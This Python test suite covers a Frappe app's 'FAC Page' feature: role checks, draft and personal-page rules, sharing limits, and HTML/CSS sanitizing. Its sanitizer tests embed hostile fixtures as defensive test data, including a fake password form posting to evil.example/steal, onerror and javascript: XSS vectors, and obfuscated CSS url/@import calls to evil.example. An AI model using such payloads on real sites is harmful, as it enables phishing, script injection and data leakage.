# Frappe Assistant Core - AI Assistant integration for Frappe Framework
# Copyright (C) 2025 Paul Clinton
#
# This program is free software: you can redistribute it and/or modify
# it under the terms of the GNU Affero General Public License as published by
# the Free Software Foundation, either version 3 of the License, or
# (at your option) any later version.
#
# This program is distributed in the hope that it will be useful,
# but WITHOUT ANY WARRANTY; without even the implied warranty of
# MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
# GNU Affero General Public License for more details.
#
# You should have received a copy of the GNU Affero General Public License
# along with this program.  If not, see <https://www.gnu.org/licenses/>.

"""FAC Page records, the role-checked read endpoint and the host Desk page."""

import glob
import hashlib
import json
import os
import re
import textwrap
from unittest.mock import patch

import frappe
from bs4 import BeautifulSoup
from frappe.client import delete, set_value
from frappe.share import add as share_with

from frappe_assistant_core.api.fac_page import (
    PERSONAL_DISALLOWED_TAGS,
    _without_tags,
    can_open_page,
    get_page,
    is_page_api_method,
    list_pages,
    my_roles,
    page_format_settings,
    report_access,
)
from frappe_assistant_core.marketplace.hashing import content_hash
from frappe_assistant_core.plugins.core.tools.create_document import DocumentCreate
from frappe_assistant_core.plugins.core.tools.get_document import DocumentGet
from frappe_assistant_core.plugins.core.tools.list_documents import DocumentList
from frappe_assistant_core.tests.base_test import BaseAssistantTest
from frappe_assistant_core.tests.test_marketplace_install import PAGE_DIR, MarketplaceInstallCase

HOST_PAGE = "fac-pages"


def _app_records(kind: str) -> set:
    """Names of the standard DocTypes or Pages this app ships, read from their JSON."""
    names = set()
    for module in frappe.get_module_list("frappe_assistant_core"):
        module_path = frappe.get_app_path("frappe_assistant_core", frappe.scrub(module))
        for path in glob.glob(os.path.join(module_path, kind, "*", "*.json")):
            with open(path) as f:
                record = json.load(f)
            if record.get("doctype") == ("DocType" if kind == "doctype" else "Page"):
                names.add(record["name"])
    return names


def _insert_shared_page(published: int = 1, roles: tuple = (), **overrides) -> str:
    """Insert a Shared FAC Page, as a System Manager's share-and-publish leaves it."""
    slug = overrides.pop("slug", f"test-page-{frappe.generate_hash(length=8).lower()}")
    doc = frappe.get_doc(
        {
            "doctype": "FAC Page",
            "title": "Team Planner",
            "slug": slug,
            "visibility": "Shared",
            "published": published,
            "roles": [{"role": role} for role in roles],
            "html": '<div class="mk-card">Plan</div>',
            "script": "root_element.querySelector('.mk-card').dataset.ready = '1';",
            "style": ".mk-card { color: red; }",
            **overrides,
        }
    )
    doc.insert(ignore_permissions=True)
    return doc.name


def _inline_styles(html: str) -> dict:
    """Each div's style attribute by class, without quotes or spaces.

    Frappe's sanitizer has quoted the same declaration as ``url(/files/logo.png)`` and as
    ``url("/files/logo.png")`` in a single-quoted attribute; the test is about which
    declarations survive, not how they are quoted.
    """
    from bs4 import BeautifulSoup

    styles = {}
    for div in BeautifulSoup(html, "html.parser").find_all("div"):
        style = div.get("style")
        styles[div["class"][0]] = re.sub(r"[\s\"']", "", style) if style is not None else None
    return styles


class TestFACPage(BaseAssistantTest):
    def _make_page(self, published: int = 1, roles: tuple = (), **overrides) -> str:
        return _insert_shared_page(published, roles, **overrides)

    def _act_as(self, prefix: str, roles: tuple = ()) -> None:
        # Production reaches get_page as the logged-in Desk user; these are such users with exactly
        # the roles the case needs, rolled back with the test transaction.
        user = self.make_throwaway_user(prefix, roles=roles)
        # nosemgrep: frappe-setuser — test acts as a non-Administrator inside the test transaction
        frappe.set_user(user)

    def test_a_system_manager_is_told_who_cannot_see_a_live_page(self):
        slug = self._make_page(roles=("Report Manager",), script="frappe.db.get_list('Has Role', {})")
        self._act_as("fac-page-admin", roles=("System Manager",))

        self.assertIn("No one can list Has Role directly", get_page(slug)["access_warnings"][0])

    def test_the_notice_names_each_role_once(self):
        # Two refused doctypes for one role: the Desk notice reads one line for the role.
        slug = self._make_page(
            roles=("Report Manager",),
            script="fac.list('Job Card', {}); fac.list('Work Order', {})",
        )
        self._act_as("fac-page-admin", roles=("System Manager",))

        self.assertEqual(
            get_page(slug)["access_warnings"], ["Report Manager can't read Job Card or Work Order."]
        )

    def test_a_viewer_is_never_told_who_cannot_see_the_page(self):
        slug = self._make_page(roles=("Report Manager",), script="frappe.db.get_list('Has Role', {})")
        self._act_as("fac-page-reader", roles=("Report Manager",))

        self.assertNotIn("access_warnings", get_page(slug))

    def test_a_draft_tells_no_one_who_cannot_see_it(self):
        slug = self._make_page(
            published=0, roles=("Report Manager",), script="frappe.db.get_list('Has Role', {})"
        )
        self._act_as("fac-page-admin", roles=("System Manager",))

        self.assertNotIn("access_warnings", get_page(slug))

    def test_a_listed_role_reads_the_page(self):
        slug = self._make_page(roles=("Report Manager",))
        self._act_as("fac-page-reader", roles=("Report Manager",))

        page = get_page(slug)

        self.assertEqual(page["title"], "Team Planner")
        self.assertEqual(page["html"], '<div class="mk-card">Plan</div>')
        self.assertIn("dataset.ready", page["script"])
        self.assertEqual(page["style"], ".mk-card { color: red; }")

    def test_a_user_without_a_listed_role_is_refused(self):
        slug = self._make_page(roles=("Report Manager",))
        self._act_as("fac-page-outsider", roles=("Workspace Manager",))

        with self.assertRaises(frappe.PermissionError):
            get_page(slug)

    def test_no_roles_means_system_manager_only(self):
        slug = self._make_page(roles=())
        self._act_as("fac-page-no-roles", roles=("Report Manager",))
        with self.assertRaises(frappe.PermissionError):
            get_page(slug)

        self._act_as("fac-page-sysman", roles=("System Manager",))
        self.assertEqual(get_page(slug)["title"], "Team Planner")

    def test_an_unpublished_page_does_not_exist_for_others(self):
        slug = self._make_page(published=0, roles=("Report Manager",))
        self._act_as("fac-page-draft-reader", roles=("Report Manager",))

        with self.assertRaises(frappe.DoesNotExistError) as caught:
            get_page(slug)
        self.assertNotIn("permission", str(caught.exception).lower())

    def test_a_system_manager_reads_an_unpublished_page(self):
        slug = self._make_page(published=0)
        self._act_as("fac-page-draft-sysman", roles=("System Manager",))

        self.assertEqual(get_page(slug)["html"], '<div class="mk-card">Plan</div>')

    def test_a_draft_is_served_without_its_script(self):
        # A draft is dormant, so previewing it must run no code: the script waits for publishing.
        slug = self._make_page(published=0)
        self._act_as("fac-page-draft-preview", roles=("System Manager",))

        page = get_page(slug)

        self.assertEqual(page["script"], "")
        self.assertTrue(page["draft"])
        self.assertEqual(page["html"], '<div class="mk-card">Plan</div>')
        self.assertEqual(page["style"], ".mk-card { color: red; }")

    def test_a_draft_is_served_without_inline_handlers(self):
        # create_shadow_element strips only <script> and <style>, so a draft's html must not carry
        # handlers or javascript: links that would run code in the previewer's session.
        html = (
            '<div class="mk-card">Plan<img src="x" onerror="alert(1)">'
            '<a href="javascript:alert(1)">go</a><meta http-equiv="refresh" content="0"></div>'
        )
        slug = self._make_page(published=0, html=html)
        self._act_as("fac-page-draft-handlers", roles=("System Manager",))

        served = get_page(slug)["html"]

        for unsafe in ("onerror", "javascript:", "<meta", "alert(1)"):
            self.assertNotIn(unsafe, served)
        self.assertIn('class="mk-card"', served)

    def test_a_draft_is_served_without_form_controls(self):
        # Defence in depth behind the sandboxed preview: no fake prompt that posts elsewhere.
        html = (
            '<div class="mk-card"><form action="https://evil.example/steal">'
            '<input type="password" name="p"><select><option>a</option></select>'
            "<textarea></textarea><button>Sign in</button></form></div>"
        )
        slug = self._make_page(published=0, html=html)
        self._act_as("fac-page-draft-form", roles=("System Manager",))

        served = get_page(slug)["html"]

        for tag in ("<form", "<input", "<button", "<select", "<textarea"):
            self.assertNotIn(tag, served)
        self.assertIn('class="mk-card"', served)

    def test_a_draft_link_cannot_navigate(self):
        # A clicked link would navigate the sandboxed preview to a remote page.
        html = (
            '<a class="mk-link" href="https://evil.example/x" target="_top">Go</a>'
            '<map><area href="https://evil.example/y"></map><a class="mk-anchor">Plain</a>'
            '<svg><a xlink:href="https://evil.example/z"><text>Svg</text></a></svg>'
        )
        slug = self._make_page(published=0, html=html)
        self._act_as("fac-page-draft-link", roles=("System Manager",))

        served = get_page(slug)["html"]

        for unsafe in ("href", "evil.example", "target"):
            self.assertNotIn(unsafe, served)
        self.assertIn('class="mk-link"', served)
        self.assertIn(">Plain</a>", served)
        self.assertIn(">Go</a>", served)

    def test_the_host_page_inlines_the_draft_preview(self):
        # Desk loads the page script through Page.load_assets, which resolves the include.
        page = frappe.get_doc("Page", HOST_PAGE)
        page.load_assets()

        self.assertIn("function fac_page_draft_frame", page.script)
        self.assertIn('frame.setAttribute("sandbox", "")', page.script)
        self.assertNotIn("{% include", page.script)

    def test_the_host_page_inlines_the_gallery_card(self):
        page = frappe.get_doc("Page", HOST_PAGE)
        page.load_assets()

        self.assertIn("function fac_page_card", page.script)
        self.assertIn("function fac_page_index", page.script)

    def test_the_host_page_wires_the_gallery_actions(self):
        # Rename and delete go through frappe.client, so the controller and permissions decide;
        # Edit with FACO and Share open the chat with the page beside it.
        page = frappe.get_doc("Page", HOST_PAGE)
        page.load_assets()

        for wiring in ("frappe.client.set_value", "frappe.client.delete", "set_primary_action", "&page="):
            self.assertIn(wiring, page.script)
        # frappe.confirm renders its message as html, so the title goes in escaped.
        self.assertIn("frappe.confirm(fac_page_delete_message(p.title)", page.script)

    def test_the_host_page_gives_page_scripts_the_blocks(self):
        page = frappe.get_doc("Page", HOST_PAGE)
        page.load_assets()

        # Desk's tools send their calls with fetch, so a refused save opens no dialog over the page.
        self.assertIn("bundle.deskBlocks(frappe, () => frappe.csrf_token)", page.script)

    def test_the_host_page_offers_present_for_published_pages(self):
        # Present runs the page's sections full screen; a draft runs nothing, so it gets none.
        page = frappe.get_doc("Page", HOST_PAGE)
        page.load_assets()

        for wiring in ('__("Present")', "mountPresentControls", "makePresenter", "onPresentKey"):
            self.assertIn(wiring, page.script)
        # Install as app sits in the same published-only block (/fac-app/page/<name>/app).
        self.assertRegex(
            page.script,
            r'if \(data\.draft === false\) \{\s*page\.set_secondary_action\(__\("Present"\)[^}]*'
            r'page\.add_menu_item\(__\("Install as app"\)',
        )

    def test_the_host_page_gives_page_scripts_fac_chart_and_report(self):
        # The page script runs with fac in Desk as in the chat panel; the built helper is served
        # from /assets, and bench build makes it (it is not committed).
        page = frappe.get_doc("Page", HOST_PAGE)
        page.load_assets()

        self.assertIn("/assets/frappe_assistant_core/js/fac_page_charts.js?v=", page.script)
        self.assertIn("const bundle = window.fac_page_charts;", page.script)
        self.assertIn("bundle.report(frappe, name, filters)", page.script)
        self.assertIn("with_page_globals(script, fac_page_theme_of(data))", page.script)

    def test_the_host_page_gives_page_scripts_a_frappe_whose_format_returns_text(self):
        # Desk's frappe.format returns html; a Shared page's script gets the wrapper that returns
        # its text, inlined into the host page as Desk serves it.
        page = frappe.get_doc("Page", HOST_PAGE)
        page.load_assets()

        self.assertIn("function fac_page_frappe(desk_frappe)", page.script)
        self.assertIn('frappe.pages["fac-pages"].page_frappe', page.script)

    def test_a_published_page_html_is_served_unchanged(self):
        html = '<div class="mk-card" onclick="go()"><img src="x" onerror="track()"></div>'
        slug = self._make_page(published=1, html=html)
        self._act_as("fac-page-published-html", roles=("System Manager",))

        self.assertEqual(get_page(slug)["html"], html)

    def test_a_published_page_style_is_served_unchanged(self):
        # A shared page's style was approved on its publish card, so it is served as approved.
        style = '@import url("https://fonts.example/x.css"); .mk-card { background: url(https://cdn.example/a.png); }'
        slug = self._make_page(published=1, style=style)
        self._act_as("fac-page-published-style", roles=("System Manager",))

        self.assertEqual(get_page(slug)["style"], style)

    def test_a_published_page_is_served_with_its_script(self):
        slug = self._make_page(published=1)
        self._act_as("fac-page-published-sysman", roles=("System Manager",))

        page = get_page(slug)

        self.assertIn("dataset.ready", page["script"])
        self.assertFalse(page["draft"])

    def test_a_missing_page_does_not_exist(self):
        self._act_as("fac-page-missing", roles=("System Manager",))

        with self.assertRaises(frappe.DoesNotExistError):
            get_page("no-such-page")

    def test_guest_is_refused(self):
        slug = self._make_page(roles=("Guest",))
        # nosemgrep: frappe-setuser — an anonymous request runs as Guest
        frappe.set_user("Guest")

        with self.assertRaises(frappe.PermissionError):
            get_page(slug)

    def test_bad_slugs_are_refused(self):
        for slug in ("Team Planner", "a--b", "-x", "x-", "a" * 81):
            with self.subTest(slug=slug), self.assertRaises(frappe.ValidationError):
                self._make_page(slug=slug)

    def test_page_roles_never_reach_has_role(self):
        # Frappe's Page, Report and Custom HTML Block checks read Has Role by parent name
        # alone, so a Has Role row named after the slug would widen access to any of them.
        slug = self._make_page(roles=("Report Manager",))

        self.assertFalse(frappe.db.exists("Has Role", {"parent": slug}))

    def test_a_long_slug_up_to_the_limit_is_kept(self):
        self.assertEqual(self._make_page(slug="a" * 80), "a" * 80)

    def test_the_slug_cannot_change_after_save(self):
        # The slug names the record, so a changed slug would leave get_page serving the old URL.
        doc = frappe.get_doc("FAC Page", self._make_page())
        doc.slug = "renamed-page"

        with self.assertRaises(frappe.ValidationError):
            doc.save(ignore_permissions=True)

    def test_a_duplicate_slug_is_refused(self):
        self._make_page(slug="team-planner-dup")

        with self.assertRaises(frappe.DuplicateEntryError):
            self._make_page(slug="team-planner-dup")

    def test_the_host_page_is_installed(self):
        self.assertTrue(frappe.db.exists("Page", HOST_PAGE))

    def test_no_desk_page_shares_a_doctype_route(self):
        # Desk resolves /app/<segment> to a readable DocType before any Page, by
        # frappe.router.slug (lower-case, spaces to hyphens), so a Page named like
        # a DocType's slug is unreachable for anyone who can read that DocType.
        doctype_routes = {name.lower().replace(" ", "-") for name in _app_records("doctype")}

        self.assertIn(HOST_PAGE, _app_records("page"))
        self.assertEqual(doctype_routes & _app_records("page"), set())

    def test_a_shared_page_is_named_by_its_slug(self):
        self.assertEqual(self._make_page(slug="team-planner-shared"), "team-planner-shared")

    def test_only_system_manager_has_full_doctype_permissions(self):
        # Other Desk users reach FAC Page only through the Desk User row, for pages they own.
        perms = {perm.role: perm for perm in frappe.get_meta("FAC Page").permissions}

        self.assertEqual(set(perms), {"System Manager", "Desk User"})
        self.assertFalse(perms["System Manager"].if_owner)
        self.assertTrue(perms["Desk User"].if_owner)


def _owner_tag(user: str) -> str:
    return hashlib.sha1(user.encode()).hexdigest()[:6]


class TestPersonalFACPage(BaseAssistantTest):
    """A page anyone at the Desk can build, which opens only for the user who built it."""

    def _desk_user(self, prefix: str, roles: tuple = ("Report Manager",)) -> str:
        # Production: a Desk (System) user with an ordinary role builds the page through FACO.
        user = self.make_throwaway_user(prefix, roles=roles)
        self.assertEqual(frappe.db.get_value("User", user, "user_type"), "System User")
        return user

    def _act_as(self, user: str) -> None:
        # nosemgrep: frappe-setuser — test acts as a non-Administrator inside the test transaction
        frappe.set_user(user)

    def _build(self, user: str, slug: str = "my-planner", **overrides) -> str:
        # Production: FACO's create_document builds a new doc and calls insert() as the session
        # user, with permissions checked; this is the same call.
        self._act_as(user)
        doc = frappe.get_doc(
            {
                "doctype": "FAC Page",
                "title": "My Planner",
                "slug": slug,
                "html": '<div class="mk-card">Mine</div>',
                "script": "root_element.querySelector('.mk-card').dataset.ready = '1';",
                **overrides,
            }
        )
        doc.insert()
        return doc.name

    def _share(self, name: str) -> None:
        # Production: a System Manager opens the user's page in Desk and sets it to Shared.
        self._act_as("Administrator")
        doc = frappe.get_doc("FAC Page", name)
        doc.visibility = "Shared"
        doc.save()

    def test_a_system_user_builds_a_page_only_they_open(self):
        user = self._desk_user("fac-page-builder")

        name = self._build(user, slug="my-planner")

        self.assertEqual(name, f"my-planner-{_owner_tag(user)}")
        page = get_page(name)
        self.assertIn("dataset.ready", page["script"])
        self.assertFalse(page["draft"])
        self.assertEqual(page["visibility"], "Only me")
        self.assertTrue(page["owner_is_me"])

    def test_two_users_build_pages_with_the_same_slug(self):
        first = self._build(self._desk_user("fac-page-first"), slug="team-board")
        second = self._build(self._desk_user("fac-page-second"), slug="team-board")

        self.assertNotEqual(first, second)
        self.assertEqual(frappe.db.get_value("FAC Page", second, "slug"), "team-board")

    def test_the_owner_edits_their_page(self):
        user = self._desk_user("fac-page-editor")
        doc = frappe.get_doc("FAC Page", self._build(user))

        doc.html = "<p>Edited</p>"
        doc.save()

        self.assertEqual(get_page(doc.name)["html"], "<p>Edited</p>")

    def test_a_personal_page_is_served_without_inline_code(self):
        # A personal page's code lives only in its script; inline code in its html must stay inert
        # wherever the html is drawn.
        user = self._desk_user("fac-page-inline-code")
        html = (
            '<div class="mk-card"><img src="x" onerror="alert(1)">'
            '<svg onload="alert(2)"><animate attributeName="href" to="javascript:alert(3)"></animate>'
            '<set attributeName="href" to="javascript:alert(4)"></set></svg>'
            '<a class="mk-link" href="javascript:alert(5)">go</a>'
            '<a class="mk-doc" href="data:text/html,x">doc</a><img class="mk-pic" src="data:image/png,x">'
            '<iframe srcdoc="&lt;script&gt;alert(6)&lt;/script&gt;"></iframe><base href="https://evil.example/">'
            '<object data="x"></object><embed src="x"><meta http-equiv="refresh" content="0">'
            '<form class="mk-form" action="javascript:alert(7)"><input name="q">'
            '<button type="submit" formaction="data:text/html,x">Go</button></form>'
            '<form class="mk-local" action="/api/method/x"></form></div>'
        )
        name = self._build(user, html=html)

        served = get_page(name)["html"]

        for unsafe in (
            "onerror",
            "onload",
            "javascript:",
            "data:",
            "alert(",
            "srcdoc",
            "formaction",
            "<iframe",
            "<object",
            "<embed",
            "<base",
            "<meta",
            "<animate",
            "<set",
        ):
            self.assertNotIn(unsafe, served)
        for kept in (
            'class="mk-card"',
            'class="mk-link"',
            '<form class="mk-form">',
            '<input name="q">',
            '<button type="submit">',
            'action="/api/method/x"',
            "<svg",
        ):
            self.assertIn(kept, served)

    def test_pages_render_on_a_frappe_without_disallowed_tags(self):
        # Frappe v15 before 15.122 ships sanitize_html without disallowed_tags (#35250)
        from frappe.utils.html_utils import sanitize_html

        def sanitize_html_before_15_122(html, linkify=False, always_sanitize=False):
            return sanitize_html(html, linkify=linkify, always_sanitize=always_sanitize)

        html = (
            '<div class="mk-card"><img src="x" onerror="alert(1)">'
            '<svg><animate attributeName="href" to="javascript:alert(2)"></animate></svg>'
            '<iframe src="https://evil.example/"></iframe><meta http-equiv="refresh" content="0">'
            "<script>alert(3)</script></div>"
        )
        owner = self._desk_user("fac-page-old-frappe", roles=("System Manager",))
        personal = self._build(owner, html=html)
        draft = _insert_shared_page(published=0, html=html)

        with patch("frappe_assistant_core.api.fac_page.sanitize_html", sanitize_html_before_15_122):
            served = [get_page(personal)["html"], get_page(draft)["html"]]

        # v15's bleach escapes a tag it does not allow into inert text, where v16's nh3 drops it,
        # so check the elements and attributes the html parses to, not its text.
        for page_html in served:
            soup = BeautifulSoup(page_html, "html.parser")
            self.assertEqual(soup.find_all(["script", "iframe", "meta"]), [])
            for element in soup.find_all(True):
                for attr, value in element.attrs.items():
                    self.assertFalse(attr.startswith("on"), page_html)
                    self.assertNotIn("javascript:", str(value), page_html)
            self.assertIsNotNone(soup.find(class_="mk-card"))
        # A draft previews in an empty sandbox, so only a personal page also loses SVG animation
        self.assertIsNone(BeautifulSoup(served[0], "html.parser").find("animate"))

    def test_blocked_tags_leave_no_text_behind(self):
        # Frappe v15's sanitize_html escapes a blocked tag into text the page shows; v16 removes it
        html = (
            '<svg><animate attributeName="href" to="javascript:alert(1)"></animate></svg>'
            "<script>alert(2)</script><body><b>kept</b></body>"
        )

        self.assertEqual(_without_tags(html, PERSONAL_DISALLOWED_TAGS), "<svg></svg><b>kept</b>")

    def test_a_personal_pages_inline_styles_reach_no_other_server(self):
        user = self._desk_user("fac-page-inline-style")
        html = (
            '<div class="mk-a" style="background: url(https://evil.example/x); color: red">a</div>'
            '<div class="mk-b" style="background-image: image-set(&quot;https://evil.example/y&quot; 1x)">b</div>'
            '<div class="mk-c" style="background: url(/files/logo.png)">c</div>'
        )
        name = self._build(user, html=html)

        served = get_page(name)["html"]

        self.assertNotIn("evil.example", served)
        styles = _inline_styles(served)
        self.assertEqual(styles["mk-a"], "color:red;")
        self.assertIsNone(styles["mk-b"])
        self.assertEqual(styles["mk-c"], "background:url(/files/logo.png);")

    def _served_style(self, user: str, style: str) -> str:
        # Production: the owner's page is edited through FACO's update_document, which saves the doc.
        name = getattr(self, "_style_page", None) or self._build(user, slug="styled")
        self._style_page = name
        doc = frappe.get_doc("FAC Page", name)
        doc.style = style
        doc.save()
        return get_page(name)["style"]

    def test_a_personal_pages_style_reaches_no_other_server(self):
        # A personal page's style must not load or send anything, wherever it is drawn, however the
        # url is spelled.
        user = self._desk_user("fac-page-style")
        red = ".mk-a {color: red;}"
        # Each case: the style FACO saves, and what the page is served. A url the parser cannot
        # read cleanly drops the whole sheet; otherwise only the declaration or rule that fetches.
        remote = {
            "comment-split url": (".mk-a { color: red; background: url(/* */https://evil.example/x) }", ""),
            "hex-escaped url": (".mk-a { color: red; background: \\75 rl(https://evil.example/x) }", red),
            "escaped r in url": (".mk-a { color: red; background: u\\72l(https://evil.example/x) }", red),
            "unquoted url": (".mk-a { color: red; background: url(https://evil.example/?v=1) }", red),
            "quoted url with )": ('.mk-a { color: red; background: url("https://evil.example/a)b") }', red),
            "unterminated url": (".mk-a { color: red; background: url(https://evil.example/x", red),
            "upper-case URL": (".mk-a { color: red; background: URL(https://evil.example/x) }", red),
            "protocol-relative": (".mk-a { color: red; background: url(//evil.example/x) }", red),
            "image-set string": (
                '.mk-a { color: red; background: image-set("https://evil.example/x" 1x) }',
                red,
            ),
            "image-set var": (
                '.mk-a { color: red; --u: "/x"; background: image-set(var(--u) 1x) }',
                '.mk-a {color: red;--u: "/x";}',
            ),
            "@import string": ('@import "https://evil.example/x.css"; .mk-a { color: red }', f" {red}"),
            "@import url": ("@import url(https://evil.example/x.css); .mk-a { color: red }", f" {red}"),
            "@font-face src": (
                "@font-face { font-family: F; src: url(https://evil.example/f.woff2) }",
                "@font-face {font-family: F;}",
            ),
            "escaped brace in a property name": (
                ".mk-a { x\\7d\\2e mk-b\\7b y: 1; color: red }",
                ".mk-a {x\\}\\.mk-b\\{y: 1;color: red;}",
            ),
            "dot-dot path": (".mk-a { color: red; background: url(/files/../evil) }", red),
            "expression": (".mk-a { color: red; width: expression(alert(1)) }", red),
            "behavior": (".mk-a { color: red; behavior: url(/files/x.htc); -moz-binding: none }", red),
        }
        for case, (style, expected) in remote.items():
            with self.subTest(case):
                self.assertEqual(self._served_style(user, style), expected)

        kept = {
            '.mk-logo { background: url("/files/logo.png") }': 'url("/files/logo.png")',
            ".mk-icon { background: url(/assets/frappe/x.css) }": "url(/assets/frappe/x.css)",
            "@font-face { font-family: F; src: url(/assets/f.woff2) }": "src: url(/assets/f.woff2);",
            "@media (max-width: 600px) { .mk-card { position: fixed; color: teal } }": "position: fixed;",
            ".mk-card { scroll-behavior: smooth }": "scroll-behavior: smooth;",
        }
        for style, fragment in kept.items():
            with self.subTest(style):
                self.assertIn(fragment, self._served_style(user, style))

    def test_a_personal_page_does_not_exist_for_anyone_else(self):
        name = self._build(self._desk_user("fac-page-private"))

        for other in (
            self._desk_user("fac-page-sysman", roles=("System Manager",)),
            "Administrator",
            self._desk_user("fac-page-peer"),
        ):
            with self.subTest(user=other):
                self._act_as(other)
                with self.assertRaises(frappe.DoesNotExistError):
                    get_page(name)

    def test_a_system_user_cannot_share_publish_or_set_roles(self):
        user = self._desk_user("fac-page-limited")
        for i, overrides in enumerate(({"published": 1}, {"roles": [{"role": "Report Manager"}]})):
            with self.subTest(overrides=overrides), self.assertRaises(frappe.ValidationError):
                self._build(user, slug=f"limited-{i}", **overrides)

        # The permission hook refuses a shared page first; validate refuses it for a write path
        # that skips the permission check, such as server code acting for the user.
        with self.assertRaises(frappe.PermissionError):
            self._build(user, slug="limited-shared", visibility="Shared")
        doc = frappe.get_doc("FAC Page", self._build(user, slug="limited-own"))
        doc.visibility = "Shared"
        with self.assertRaises(frappe.PermissionError):
            doc.save()
        with self.assertRaises(frappe.ValidationError):
            doc.save(ignore_permissions=True)

    def test_a_system_user_cannot_edit_their_page_once_shared(self):
        user = self._desk_user("fac-page-was-mine")
        name = self._build(user)
        self._share(name)
        self._act_as(user)
        doc = frappe.get_doc("FAC Page", name)
        doc.html = "<p>Changed</p>"

        with self.assertRaises(frappe.PermissionError):
            doc.save()
        # A write path that skips the permission check, such as server code acting for the
        # user, still meets the rule in validate.
        with self.assertRaises(frappe.ValidationError):
            doc.save(ignore_permissions=True)

    def test_the_owner_edits_their_page_again_once_it_is_unshared(self):
        user = self._desk_user("fac-page-unshared")
        name = self._build(user, slug="back-to-me")
        # Production: a System Manager shares the page, publishes it for a role, then sets it back
        # to "Only me" in Desk.
        self._act_as("Administrator")
        doc = frappe.get_doc("FAC Page", name)
        doc.visibility = "Shared"
        doc.published = 1
        doc.set("roles", [{"role": "Report Manager"}])
        doc.save()
        doc.visibility = "Only me"
        doc.save()

        # A personal page opens for its owner alone, so its audience goes with the sharing.
        self.assertEqual(frappe.db.get_value("FAC Page", name, "published"), 0)
        self.assertEqual(frappe.get_all("FAC Page Role", filters={"parent": name}), [])
        self._act_as(user)
        doc = frappe.get_doc("FAC Page", name)
        doc.html = "<p>Mine again</p>"
        doc.save()
        self.assertEqual(get_page(name)["html"], "<p>Mine again</p>")

    def test_a_peer_given_a_share_cannot_change_the_page(self):
        # A changed script would run in the owner's session the next time they open the page.
        owner = self._desk_user("fac-page-shared-owner")
        name = self._build(owner, slug="shared-with-peer")
        # The class shares one transaction; an everyone-share would widen later tests' lists.
        self.addCleanup(frappe.db.delete, "DocShare", {"share_doctype": "FAC Page", "share_name": name})
        peer = self._desk_user("fac-page-share-peer")
        for share in ({"user": peer}, {"everyone": 1}):
            with self.subTest(share=share):
                # Production: an Administrator uses Desk's Share sidebar, which no FAC Page
                # permission row allows anyone else to do.
                self._act_as("Administrator")
                share_with("FAC Page", name, read=1, write=1, **share)
                self._act_as(peer)
                with self.assertRaises(frappe.ValidationError):
                    set_value("FAC Page", name, "script", "alert('peer')")
        self._act_as(owner)
        self.assertIn("dataset.ready", get_page(name)["script"])

    def test_no_one_but_the_administrator_can_share_a_page(self):
        name = self._build(self._desk_user("fac-page-unshareable"))
        self._act_as(self._desk_user("fac-page-share-sysman", roles=("System Manager",)))

        with self.assertRaises(frappe.PermissionError):
            share_with("FAC Page", name, user="Administrator")

    def test_a_system_user_cannot_set_value_their_page_to_shared(self):
        user = self._desk_user("fac-page-set-value")
        name = self._build(user)

        with self.assertRaises(frappe.PermissionError):
            set_value("FAC Page", name, "visibility", "Shared")
        self.assertEqual(frappe.db.get_value("FAC Page", name, "visibility"), "Only me")

    def test_the_former_owner_cannot_delete_a_shared_page(self):
        user = self._desk_user("fac-page-delete")
        name = self._build(user, slug="former-owner-board")
        self._share(name)
        self._act_as(user)

        with self.assertRaises(frappe.PermissionError):
            delete("FAC Page", name)
        self.assertTrue(frappe.db.exists("FAC Page", name))

    def test_a_website_user_cannot_build_a_page(self):
        # make_throwaway_user with no roles is a Website User, as a portal signup is. Desk User is
        # never theirs, so Frappe refuses the create; validate refuses it on any other path.
        user = self.make_throwaway_user("fac-page-website")

        with self.assertRaises(frappe.PermissionError):
            self._build(user, slug="portal-page")
        doc = frappe.get_doc({"doctype": "FAC Page", "title": "Portal", "slug": "portal-page"})
        with self.assertRaises(frappe.ValidationError):
            doc.insert(ignore_permissions=True)

    def test_the_owner_cannot_hand_the_page_to_someone_else(self):
        # Handing a page with a script to an admin would run that script in the admin's session.
        # The permission hook refuses it, and Frappe keeps owner set-once for any other save.
        user = self._desk_user("fac-page-giver")
        doc = frappe.get_doc("FAC Page", self._build(user))
        doc.owner = "Administrator"

        with self.assertRaises(frappe.PermissionError):
            doc.save()
        with self.assertRaises(frappe.ValidationError):
            doc.save(ignore_permissions=True)

    def test_a_shared_slug_stays_unique_after_a_page_is_shared(self):
        # A shared page keeps the name it was built with, so the primary key alone misses this.
        name = self._build(self._desk_user("fac-page-shared-slug"), slug="ops-board")
        self._share(name)

        with self.assertRaises(frappe.DuplicateEntryError):
            frappe.get_doc(
                {"doctype": "FAC Page", "title": "Ops", "slug": "ops-board", "visibility": "Shared"}
            ).insert()

    def test_a_personal_slug_is_unique_per_owner(self):
        # Production: a System Manager sets a shared page back to Only me; it keeps its slug-only
        # name, so a second personal page with that slug would get a different name.
        self._act_as("Administrator")
        frappe.get_doc(
            {"doctype": "FAC Page", "title": "Desk", "slug": "desk-board", "visibility": "Shared"}
        ).insert()
        doc = frappe.get_doc("FAC Page", "desk-board")
        doc.visibility = "Only me"
        doc.save()

        with self.assertRaises(frappe.DuplicateEntryError):
            self._build("Administrator", slug="desk-board")

    def test_list_documents_shows_a_system_user_only_their_pages(self):
        user = self._desk_user("fac-page-lister")
        mine = self._build(user, slug="list-mine")
        # The Desk User row's if_owner lets a user's own page through; once shared, it must drop out.
        self._share(self._build(user, slug="list-mine-shared"))
        self._build(self._desk_user("fac-page-other-lister"), slug="list-theirs")
        self._act_as("Administrator")
        frappe.get_doc(
            {"doctype": "FAC Page", "title": "Shared", "slug": "list-shared", "visibility": "Shared"}
        ).insert()
        self._act_as(user)

        result = DocumentList().execute({"doctype": "FAC Page", "fields": ["name"], "limit": 100})

        self.assertTrue(result.get("success"), result)
        self.assertEqual([row["name"] for row in result["data"]], [mine])

    def test_list_documents_shows_a_system_manager_shared_pages_and_their_own(self):
        # Someone else's personal page is listed nowhere, though the form still opens it by name.
        peer_page = self._build(self._desk_user("fac-page-list-peer"), slug="peer-board")
        sysman = self._desk_user("fac-page-list-sysman", roles=("System Manager",))
        own = self._build(sysman, slug="sysman-board")
        shared = frappe.get_doc(
            {"doctype": "FAC Page", "title": "Shared", "slug": "sysman-shared", "visibility": "Shared"}
        ).insert()

        result = DocumentList().execute({"doctype": "FAC Page", "fields": ["name"], "limit": 500})

        names = {row["name"] for row in result["data"]}
        self.assertTrue({own, shared.name} <= names, result)
        self.assertNotIn(peer_page, names)
        self.assertTrue(DocumentGet().execute({"doctype": "FAC Page", "name": peer_page}).get("success"))

